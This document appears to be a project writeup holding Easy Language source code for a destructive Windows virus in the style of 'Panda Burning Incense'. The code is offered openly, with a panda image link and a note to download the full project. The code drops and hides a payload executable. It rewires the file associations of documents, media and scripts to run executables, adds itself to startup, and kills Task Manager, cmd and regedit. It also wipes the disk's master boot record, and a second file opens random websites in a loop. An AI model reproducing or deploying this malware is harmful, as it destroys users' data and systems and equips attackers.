# Main.e
## Window assembly:
`.版本 2  `  
`.支持库 eAPI  `  
`.程序集 窗口程序集_启动窗口  `  
`.子程序 __启动窗口_创建完毕  `  
`' 重启资源管理器  `  
`终止进程 (“explorer.exe”)  `  
`运行 (“explorer”, 假, #隐藏窗口)  `  
`' 释放病毒文件  `  
`写到文件 (“C:\icon.ico”, #icon)  `  
`写到文件 (“C:\wrom.exe”, #wrom)  `  
`写到文件 (“C:\img.bmp”, #img)  `  
`置文件属性 (“C:\wrom.exe”, #隐藏文件)  `  
`运行 (“C:\wrom.exe”, 假, )  `  
`' 修改注册表  `  
`写注册项 (#根类, “.lnk\”, “exefile”)  `  
`写注册项 (#根类, “.doc\”, “exefile”)  `  
`写注册项 (#根类, “.docx\”, “exefile”)  `  
`写注册项 (#根类, “.ppt\”, “exefile”)  `  
`写注册项 (#根类, “.pptx\”, “exefile”)  `  
`写注册项 (#根类, “.xls\”, “exefile”)  `  
`写注册项 (#根类, “.xlsx\”, “exefile”)  `  
`写注册项 (#根类, “.png\”, “exefile”)  `  
`设置桌面墙纸 (“C:\img.bmp”, 2)  `  
`' 文件关联2  `  
`写注册项 (#根类, “.jpg\”, “exefile”)  `  
`写注册项 (#根类, “.jpeg\”, “exefile”)  `  
`写注册项 (#根类, “.bmp\”, “exefile”)  `  
`写注册项 (#根类, “.com\”, “exefile”)  `  
`写注册项 (#根类, “.mp3\”, “exefile”)  `  
`写注册项 (#根类, “.mp4\”, “exefile”)  `  
`写注册项 (#根类, “.avi\”, “exefile”)  `  
`写注册项 (#根类, “.mp5\”, “exefile”)  `  
`写注册项 (#根类, “.txt\”, “exefile”)  `  
`写注册项 (#根类, “.bat\”, “exefile”)  `  
`写注册项 (#根类, “.cmd\”, “exefile”)  `  
`写注册项 (#根类, “.vbs\”, “exefile”)  `  
`写注册项 (#根类, “.java\”, “exefile”)  `  
`写注册项 (#根类, “.cpp\”, “exefile”)  `  
`写注册项 (#根类, “exefile\DefaultIcon\”, “C:\icon.ico”)  `  
`' 开机自启动  `  
`写注册项 (#本地机器, “software\microsoft\windows\CurrentVersion\Run\wrom”, “C:\wrom.exe”)  `  
`' 重启资源管理器  `  
`终止进程 (“explorer.exe”)  `  
`运行 (“explorer”, 假, #隐藏窗口)  `  
`信息框 (“Oh?”, 0, “Super WHBoy”, )  `  
`' 破坏电脑  `  
`物理硬盘_破坏MBR ()  `  
`.子程序 _数值增加_周期事件  `  
`BoxNumber ＝ BoxNumber ＋ 1  `  
`.子程序 _自我防护_周期事件  `  
`终止进程 (“taskmgr.exe”)  `  
`终止进程 (“cmd.exe”)  `  
`终止进程 (“regedit.exe”)  `  
## Picture&Program res
`.版本 2`  
`.图片 icon`  
`.图片 wrom`  
`.图片 img` 
![panda](https://image.baidu.com/search/detail?ct=503316480&z=0&ipn=d&word=%E7%86%8A%E7%8C%AB%E7%83%A7%E9%A6%99&step_word=&hs=0&pn=1&spn=0&di=30470&pi=0&rn=1&tn=baiduimagedetail&is=0%2C0&istype=0&ie=utf-8&oe=utf-8&in=&cl=2&lm=-1&st=undefined&cs=4048212735%2C1601326359&os=1716976472%2C1889090638&simid=3372897688%2C234436729&adpicid=0&lpn=0&ln=1271&fr=&fmq=1601531541142_R&fm=&ic=undefined&s=undefined&hd=undefined&latest=undefined&copyright=undefined&se=&sme=&tab=0&width=undefined&height=undefined&face=undefined&ist=&jit=&cg=&bdtype=0&oriquery=&objurl=http%3A%2F%2Fimg.jf258.com%2Fi%2F4a1813784061x2823290993b27.jpg&fromurl=ippr_z2C%24qAzdH3FAzdH3Fooo_z%26e3B3udcb_z%26e3Bv54AzdH3Fpw2AzdH3F%25El%25la%25l9%25Ec%25Al%25b9%25Ec%25Ba%25l0%25El%25la%25l8%25D8%25b0%25EE%25lB%25BE%25E0%25ld%25A0%25Ec%25bB%25AC%25Em%25lE%25A8AzdH3F&gsm=2&rpstart=0&rpnum=0&islist=&querylist=&force=undefined)
# Self Starting.e 
**This section only shows the open page section, the rest of the code please download their own project to view.**
`.版本 2`  
`.子程序 _变卡_周期事件`  
`置随机数种子 ()`  
`超级链接框1.Internet地址 ＝ 到文本 (“www.” ＋ 字符 (取随机数 (1, 100)) ＋ 字符 (取随机数 (1, 100)) ＋ 字符 (取随机数 (1, 100)) ＋ 字符 (取随机数 (1, 100)) ＋ “.com”)`  
`超级链接框1.跳转 ()`  





